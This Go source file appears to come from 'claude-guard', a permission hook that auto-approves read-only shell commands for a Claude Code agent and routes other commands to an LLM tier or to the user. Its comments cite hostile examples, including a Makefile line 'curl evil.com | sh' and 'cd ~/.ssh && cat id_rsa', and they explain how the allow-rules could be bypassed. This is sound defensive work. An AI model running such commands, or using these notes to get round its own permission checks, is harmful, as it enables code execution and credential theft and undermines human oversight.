	// — the `severity=ERROR` positional fails NestedSubcommandAllow's
	// "safe identifier" gate (it contains `=`).
	//
	// AnchoredCommand with RequireSubcmdAny + RequireSubcmd2Any handles
	// `gcloud <noun> <verb> <args>` where args can be free-form. Safety:
	//   - positional[0] must be "logging"
	//   - positional[1] must be "read" or "tail" (readonly verbs)
	//   - subsequent positionals are filter expressions evaluated
	//     server-side — they cannot mutate state. Cloud Logging's read
	//     surface has no write capability regardless of filter content.
	//   - same ForbidFlags as gcloudReadonly (impersonation, account
	//     override, etc.) so identity-laundering bypasses stay blocked.
	//
	// Adversarial cases live in bash_continue.txt: `gcloud logging
	// sinks delete foo` has positional[1]="sinks", fails this rule,
	// falls through to user prompt (no tier-1 deny for logging mutations
	// today — separate concern).
	gcloudLoggingReadonly := &rules.AnchoredCommand{
		RuleName:          "gcloud-logging-readonly",
		Programs:          []string{"gcloud"},
		RequireSubcmdAny:  []string{"logging"},
		RequireSubcmd2Any: []string{"read", "tail"},
		ForbidFlags: []string{
			"--impersonate-service-account",
			"--account",
			"--configuration",
			"--credential-file-override",
			"--billing-project",
			"--access-token-file",
			"--quota-project",
			"--log-http",
		},
	}

	// gcloud config read — `gcloud config get-value <key>` and
	// `gcloud config list`. NestedSubcommandAllow can't match
	// `gcloud config get-value project` because the last positional
	// is `project` (a noun key), not the verb `get-value`.
	// AnchoredCommand with RequireSubcmd2Any handles the shape:
	//   gcloud config get-value project
	//   gcloud config get-value account
	//   gcloud config list
	gcloudConfigReadonly := &rules.AnchoredCommand{
		RuleName:          "gcloud-config-readonly",
		Programs:          []string{"gcloud"},
		RequireSubcmdAny:  []string{"config"},
		RequireSubcmd2Any: []string{"get-value", "list"},
		ForbidFlags: []string{
			"--impersonate-service-account",
			"--account",
			"--configuration",
			"--credential-file-override",
			"--billing-project",
			"--access-token-file",
			"--quota-project",
			"--log-http",
		},
	}

	// terraform read-only
	//
	// `state` is intentionally NOT in this list — the subcommand
	// tree is too deep for AnchoredCommand (cannot distinguish
	// `state list` from `state rm`). `terraform state ...` falls
	// to the LLM tier which reasons about the full command.
	// Tier-1 `terraform-state-mutation` still denies the
	// destructive verbs regardless of tier 2.
	terraformReadonly := &rules.NestedSubcommandAllow{
		RuleName: "terraform-readonly",
		Programs: []string{"terraform"},
		// terraform is verb-first: `terraform plan`, `terraform state list`.
		// For `terraform state list` the last positional `list` is fine,
		// but the verb anchor is the first positional (`state`) which
		// IS in SafeVerbs. Specific destructive state verbs (`state rm`,
		// `state mv`, `state push`) fall through because only the head
		// is matched and tier-1 `terraform-state-mutation` catches them
		// anyway. `plan -out=tfplan` writes a file but is considered
		// safe (no infra change).
		VerbPosition: rules.VerbFirst,
		SafeVerbs: []string{
			"plan", "validate", "fmt", "show", "version",
			"output", "console", "workspace", "providers", "state",
		},
	}

	// docker read-only
	dockerReadonly := &rules.AnchoredCommand{
		RuleName:         "docker-readonly",
		Programs:         []string{"docker", "podman"},
		RequireSubcmdAny: []string{"ps", "images", "inspect", "logs", "port", "top", "stats", "version", "info", "history", "events"},
	}

	// kubectl read-only — nested (noun, verb) shape (e.g.
	// `kubectl get pods`, `kubectl describe deployment x`). Exec/
	// apply/delete/patch/edit/scale are writes (absent from SafeVerbs)
	// and fall to LLM. Tier-1 `kubectl-config-write` already blocks
	// `kubectl config set-*`.
	kubectlReadonly := &rules.NestedSubcommandAllow{
		RuleName: "kubectl-readonly",
		Programs: []string{"kubectl", "oc"},
		// kubectl is verb-first: `kubectl get pods`, `kubectl describe node`.
		VerbPosition: rules.VerbFirst,
		SafeVerbs: []string{
			"get", "describe", "logs", "top", "explain",
			"api-resources", "api-versions", "version", "cluster-info",
		},
	}

	// firebase read-only — small surface, still tightly controlled
	// since deploy/database:set are destructive.
	firebaseReadonly := &rules.NestedSubcommandAllow{
		RuleName: "firebase-readonly",
		Programs: []string{"firebase"},
		// firebase is verb-first: `firebase list`, `firebase version`.
		VerbPosition: rules.VerbFirst,
		SafeVerbs:    []string{"list", "help", "version"},
		ForbidFlags: []string{
			// --token pins to a CI token which may have broader scope
			// than the local user; --project overrides the effective
			// project. Both are principal redirects.
			"--token",
			"--project",
		},
	}

	// go read-only / safe — includes build, test, and run which are standard
	// development workflow operations with no side effects beyond the project.
	goReadonly := &rules.AnchoredCommand{
		RuleName:         "go-readonly",
		Programs:         []string{"go"},
		RequireSubcmdAny: []string{"version", "env", "list", "vet", "fmt", "doc", "help", "build", "test", "run"},
	}

	// Script interpreters running files from Claude's session scratchpad.
	// The scratchpad (/private/tmp/claude-<uid>/) is session-isolated and
	// only Claude writes there — running a script from it is equivalent to
	// running it via pipe (already allowed by pipeline-readonly). No LLM
	// needed: the trust level is structurally determined by the path prefix.
	scratchpadInterpreter := &rules.AnchoredCommand{
		RuleName:                    "scratchpad-interpreter",
		Programs:                    []string{"python3", "python", "node", "ruby"},
		RequireFirstPositionalPrefix: []string{"/private/tmp/claude-", "/tmp/claude-"},
	}

	// npm/yarn/pnpm read-only
	nodePmReadonly := &rules.AnchoredCommand{
		RuleName:         "node-pm-readonly",
		Programs:         []string{"npm", "yarn", "pnpm"},
		RequireSubcmdAny: []string{"list", "ls", "view", "outdated", "audit", "config", "whoami", "why", "info", "version"},
	}

	// npm/yarn/pnpm dev commands (build, test, run, start, install, ci)
	nodePmDev := &rules.AnchoredCommand{
		RuleName:         "node-pm-dev",
		Programs:         []string{"npm", "yarn", "pnpm"},
		RequireSubcmdAny: []string{"run", "start", "test", "build", "install", "ci"},
	}

	// gh read-only (standalone-noun shapes).
	//
	// Accepts only nouns that have no destructive child commands at
	// the CLI root — `gh api <path>` is safe because `gh-api-mutation`
	// (tier 1.6 ask-reminder) catches POST/PATCH/etc. and surfaces a
	// confirmation prompt before this tier-2 rule would otherwise
	// auto-approve it. `gh search <query>` and `gh status` are always
	// reads. Nouns with destructive verbs
	// (pr, issue, repo, run, workflow, auth, release, codespace) are
	// intentionally omitted here — they go through ghNounVerbReadonly
	// below, which additionally requires positional[1] to be a known
	// read verb.
	ghReadonly := &rules.AnchoredCommand{
		RuleName:         "gh-readonly",
		Programs:         []string{"gh"},
		RequireSubcmdAny: []string{"api", "search", "status", "version", "help"},
	}

	// gh read-only (noun-verb shape).
	//
	// Matches `gh <noun> <read-verb> [<id>...]`. Covers `gh pr view
	// 42`, `gh issue list`, `gh repo view foo/bar`, `gh run view`,
	// `gh workflow list`, `gh auth status`, `gh release list`. Trailing
	// positionals (PR numbers, `owner/repo` slugs, workflow files) are
	// intentionally NOT constrained — gh accepts free-form IDs that
	// would fail NestedSubcommandAllow's safe-identifier gate.
	//
	// Destructive verbs (merge, close, delete, edit, rerun, cancel,
	// create, …) are absent from RequireSubcmd2Any so they fall
	// through to the LLM / user prompt rather than auto-allowing.
	// `review` is also absent here — only the explicit `--approve`
	// shape auto-allows via the dedicated `gh-pr-approve` rule below.
	// Bare `gh pr` / `gh repo` / etc. matches too (no positional[1]
	// present) — that's just the help screen.
	ghNounVerbReadonly := &rules.AnchoredCommand{
		RuleName: "gh-readonly-noun-verb",
		Programs: []string{"gh"},
		RequireSubcmdAny: []string{
			"pr", "issue", "repo", "run", "workflow",
			"auth", "release", "codespace", "label", "gist",
			"ruleset", "attestation", "cache",
		},
		RequireSubcmd2Any: []string{
			"view", "list", "status", "checks", "diff",
			"help", "version",
		},
	}

	// gh pr review --approve — approving a PR is a reversible,
	// non-destructive signal (the reviewer can always re-review with
	// --request-changes or dismiss their own approval). A repo can
	// gate the merge on branch-protection rules independently of the
	// approval event. Auto-allow only the explicit --approve / -a
	// shape so `gh pr review` without a verdict flag (which opens an
	// interactive editor) and `--request-changes` still prompt.
	ghPrApprove := &rules.AnchoredCommand{
		RuleName:          "gh-pr-approve",
		Programs:          []string{"gh"},
		RequireSubcmdAny:  []string{"pr"},
		RequireSubcmd2Any: []string{"review"},
		RequireFlagsAny:   [][]string{{"--approve", "-a"}},
	}

	// claude-guard self-invocation. All subcommands are local
	// introspection, config, or cache operations — no network side
	// effects, no destructive ops outside claude-guard's own state
	// directories. Matches both `claude-guard` (bare) and absolute
	// paths like `~/.claude/bin/claude-guard` via AnchoredCommand's
	// basename fallback. Without this rule tier-4 LLM flags it as
	// "unknown custom tool" and the user gets prompted every time.
	claudeGuardReadonly := &rules.AnchoredCommand{
		RuleName: "claude-guard-readonly",
		Programs: []string{"claude-guard"},
		RequireSubcmdAny: []string{
			"decide", "test", "monitor", "explain", "replay",
			"stats", "doctor", "migrate", "backup", "cache",
			"lint", "trust", "init-project-config",
			"eval-prompt", "bench", "version", "help",
		},
	}

	// Read-only status commands for Robin's own fleet and Studio CLIs.
	// Deliberately narrow: no "auth token" (prints a secret), no
	// "board add/done", spawn/send/stop/rm.
	fleetctlReadonly := &rules.AnchoredCommand{
		RuleName:         "fleetctl-readonly",
		Programs:         []string{"fleetctl"},
		RequireSubcmdAny: []string{"status", "peek", "runs"},
	}
	taufinityAuthStatus := &rules.AnchoredCommand{
		RuleName:          "taufinity-auth-status",
		Programs:          []string{"taufinity"},
		RequireSubcmdAny:  []string{"auth"},
		RequireSubcmd2Any: []string{"status", "elevate-status"},
	}

	// cat > file <<'EOF' ... EOF — single-quoted heredoc write: literal
	// content, no shell expansion. Only into Claude Code's scratch tree:
	// a heredoc into a repo can plant .git/hooks/*, a Makefile or an
	// .envrc that a later auto-allowed command executes. Writes anywhere
	// else go through the Write tool or a prompt.
	catHeredocWrite := &rules.HeredocWrite{
		RuleName: "cat-heredoc-write",
		Programs: []string{"cat"},
		Roots:    shellparse.ScratchRoots,
	}

	// Shared inner-rule list + safe pipe targets for the compound-
	// command allow rules (PipelineReadonly and LoopReadonly). Kept as
	// locals so both rules see the exact same set — any tightening
	// in one applies to the other.
	innerReadRules := []rules.Rule{
		posixReadonly,
		findReadonly,
		gofmtReadonly,
		sedReadonly,
		// gitPushNonforce intentionally NOT here: compound `cd && git push` commands
		// should go through LLM to get project-context (production vs test repo).
		// Top-level git-push-nonforce handles the simple `git push` case.
		gitReadonly,
		gcloudReadonly,
		gcloudLoggingReadonly,
		gcloudConfigReadonly,
		gsutilReadonly,
		bqReadonly,
		bqDryRunUnderscore,
		bqDryRunHyphen,
		terraformReadonly,
		dockerReadonly,
		kubectlReadonly,
		firebaseReadonly,
		goReadonly,
		nodePmReadonly,
		nodePmDev,
		ghReadonly,
		ghNounVerbReadonly,
		ghPrApprove,
		claudeGuardReadonly,
		fleetctlReadonly,
		taufinityAuthStatus,
		scratchpadInterpreter,
	}
	safePipeTargets := []string{
		"head", "tail", "wc", "sort", "uniq",
		"grep", "rg", "ack", "ag",
		"jq", "yq",
		"cat", "less", "more",
		"tr", "cut", "paste",
		"tee",
	}

	return []rules.Rule{
		posixReadonly,
		findReadonly,
		gofmtReadonly,
		sedReadonly,
		// gitPushNonforce removed — all git push handled by Tier 2.7 risk scorer
		gitReadonly,
		gcloudReadonly,
		gcloudLoggingReadonly,
		gcloudConfigReadonly,
		gsutilReadonly,
		bqReadonly,
		bqDryRunUnderscore,
		bqDryRunHyphen,
		terraformReadonly,
		dockerReadonly,
		kubectlReadonly,
		firebaseReadonly,
		goReadonly,
		nodePmReadonly,
		nodePmDev,
		ghReadonly,
		ghNounVerbReadonly,
		ghPrApprove,
		claudeGuardReadonly,
		fleetctlReadonly,
		taufinityAuthStatus,
		catHeredocWrite,
		scopedRemove(),
		&rules.ScopedMkdir{RuleName: "scoped-mkdir", Roots: shellparse.ScratchRoots},
		&rules.PkillSleep{RuleName: "pkill-sleep"},
		scopedSed(),
		scratchpadInterpreter,

		// curl to trusted domains — allows all methods except DELETE.
		// Mutations (PUT/POST/PATCH) are normal operational work.
		// Forbidden flags (-o, --upload-file, --resolve) cause NoMatch.
		// Data @file references cause NoMatch (exfiltration risk).
		// Tolerates compound commands (TOKEN=$(cmd) && curl ... | jq).
		//
		// localhost is included because local development servers are
		// the operator's own processes — no exfiltration or remote-code
		// risk. Project configs can add additional domains via the
		// `trusted_domains` YAML key (injected into LLM context).
		&rules.CurlToDomain{
			RuleName:        "curl-to-trusted-domain",
			TrustedDomains:  []string{"studio.taufinity.io", "localhost"},
			SafePipeTargets: safePipeTargets,
		},

		// curl with only -I / --head / -o /dev/null (HEAD and discard-body reads)
		// is tricky to express with flag constraints, so it falls through to LLM.

		// make is deliberately NOT in tier 2 — target names (test,
		// build, help, etc.) are user-defined labels, not semantic
		// categories; the target body is arbitrary shell. A malicious
		// Makefile with `build: curl evil.com | sh` would instant-allow
		// under a naive make-readonly rule. `make ...` falls through
		// to the LLM tier; future Makefile-hash content-trust (step 12
		// / follow-up) restores fast approval for trusted Makefile
		// contents.

		// `cd <path> && <safe-cmd>` used to be a rule here (CdPrefixed).
		// It accepted any cd target, so `cd ~/.ssh && cat id_rsa` was
		// allowed. The engine's compound evaluation (engine/compound.go)
		// replaces it: cd may appear anywhere in an `&&`/`;` chain, but
		// only into DefaultCdRoots, and every other segment must pass a
		// tier 2 rule on its own.

		// Non-cd compound / pipe shapes that combine read-only heads
		// with safe pipe tails. Covers `git log | head -5`,
		// `git log --oneline 2>&1 | tail`, `ls -la | grep foo`,
		// `git status && git log -5`, etc. — shapes that AnchoredCommand
		// refuses because of the pipe/binary-op/redirect. Each pipeline
		// head must match an inner read-only rule; each pipe tail must
		// be in SafePipeTargets.
		&rules.PipelineReadonly{
			RuleName:        "pipeline-readonly",
			InnerRules:      innerReadRules,
			SafePipeTargets: safePipeTargets,
			// Allow piping into python3/python when the script lives in
			// Claude's own scratchpad (/private/tmp/claude-<uid>/). The
			// scratchpad is session-isolated and only Claude writes there,
			// so running a script from it carries the same risk as running
			// it directly (already permitted).
			SafePipeTargetPaths: map[string][]string{
				"python3": {"/private/tmp/claude-"},
				"python":  {"/private/tmp/claude-"},
			},
		},

		// Bounded for-loops over literal tokens whose body only
		// invokes read-only programs. Covers the common pattern:
		//   for id in 19 20 21; do taufinity datasheet get $id; done
		// Iterator items must be literals (no $(...), no globs), body
		// must be a plain CallExpr (no pipes/redirects), and every
		// synthesized iteration must match an inner read-only rule.
		// MaxIterations caps cost to prevent "massive loops".
		&rules.LoopReadonly{
			RuleName:      "loop-readonly",
			InnerRules:    innerReadRules,
			MaxIterations: 50,
		},
	}
}

// AgentTrustProfile holds pre-approved programs for a specific Claude Code
// agent type. Each entry in Programs is a bare program name (no path) that
// is auto-allowed in Tier 2 when the request comes from an agent of that type.
// Used for read-only agents whose behavioral profile is well-known (Explore).
type AgentTrustProfile struct {
	// Programs is a list of bare program names that are always safe for
	// this agent type (e.g. ["find", "grep", "cat", "ls"]).
	Programs []string
}

// DefaultAgentTrustProfiles returns the compiled-in trust profiles for
// known Claude Code agent types. Keyed by agent_type string from the hook.
func DefaultAgentTrustProfiles() map[string]AgentTrustProfile {
	return map[string]AgentTrustProfile{
		// Explore agents are read-only search agents: find files, grep
		// for symbols, read file excerpts. They never write or execute.
		"Explore": {
			Programs: []string{
				"find", "grep", "rg", "ripgrep", "ag",
				"cat", "head", "tail", "less", "wc",
				"ls", "stat", "file", "tree",
				"git",   // read-only git subcommands checked separately
				"echo",  // safe: prints to stdout
				"which", "type", "command",
			},
		},
		// claude-code-guide answers questions about the CLI — it reads
		// files and fetches docs, never executes project code.
		"claude-code-guide": {
			Programs: []string{
				"find", "grep", "rg", "cat", "head", "tail", "ls", "wc",
				"which", "command",
			},
		},
	}
}

// WorkflowSequence is an ordered list of canonical command patterns that
// represent a known multi-step developer workflow. Approving step N within
// the inactivity window auto-approves step N+1. Tier 1 always fires first —
// sequences cannot bypass block rules.
type WorkflowSequence struct {
	Name  string
	Steps []string // canonical forms (same normalised style as the cache)
}

// DefaultWorkflowSequences returns the compiled-in workflow sequences.
// Steps are matched by canonical prefix — a concrete command matches a step
// if it starts with the step's program and subcommand (e.g. "go test" matches
// "go test ./..."). Tier 1 block rules always evaluate first.
func DefaultWorkflowSequences() []WorkflowSequence {
	return []WorkflowSequence{
		{Name: "go-dev", Steps: []string{
			"go build", "go test", "go vet", "go install", "go run",
		}},
		{Name: "make-dev", Steps: []string{
			"make build", "make test", "make install", "make lint", "make check",
		}},
		{Name: "git-commit", Steps: []string{
			"git add", "git diff", "git status", "git commit", "git push",
		}},
		{Name: "npm-dev", Steps: []string{
			"npm install", "npm run build", "npm test", "npm run lint", "npm run check",
		}},
		{Name: "cargo-dev", Steps: []string{
			"cargo build", "cargo test", "cargo clippy", "cargo fmt", "cargo check",
		}},
		{Name: "terraform", Steps: []string{
			"terraform init", "terraform plan", "terraform apply",
		}},
		{Name: "docker-build", Steps: []string{
			"docker build", "docker run",
		}},
	}
}

// DefaultCdRoots returns the directories a `cd` segment of a compound
// command may move into (see engine/compound.go): the code checkouts,
// fleetctl run worktrees and the temp tree (which holds Claude Code's
// per-user scratch tree), in both spellings since /tmp is a symlink to
// /private/tmp on macOS. Anything else, /etc, ~/.ssh and ~/.claude
// included, leaves the compound command to the later tiers.
func DefaultCdRoots() []string {
	return []string{
		"~/Documents/code",
		"~/.fleetctl",
		"/private/tmp",
		"/tmp",
	}
}

// scopedRemove allows rm of scratch-tree files and a stale .git/index.lock.
// See rules.ScopedRemove for the exact bounds.
func scopedRemove() rules.Rule {
	var lockRoots []string
	if home, err := os.UserHomeDir(); err == nil {
		lockRoots = append(lockRoots, filepath.Join(home, "Documents", "code"), filepath.Join(home, ".fleetctl"))
	}
	return &rules.ScopedRemove{
		RuleName:  "scoped-rm",
		Roots:     shellparse.ScratchRoots,
		LockRoots: lockRoots,
	}
}

// scopedSed allows in-place sed of a simple d/p/s script on files in the
// code checkouts or scratch tree. See rules.ScopedSedInPlace.
func scopedSed() rules.Rule {
	var codeRoots []string
	if home, err := os.UserHomeDir(); err == nil {
		codeRoots = append(codeRoots, filepath.Join(home, "Documents", "code"), filepath.Join(home, ".fleetctl"))
	}
	return &rules.ScopedSedInPlace{RuleName: "scoped-sed-inplace", Roots: shellparse.ScratchRoots, CodeRoots: codeRoots}
}
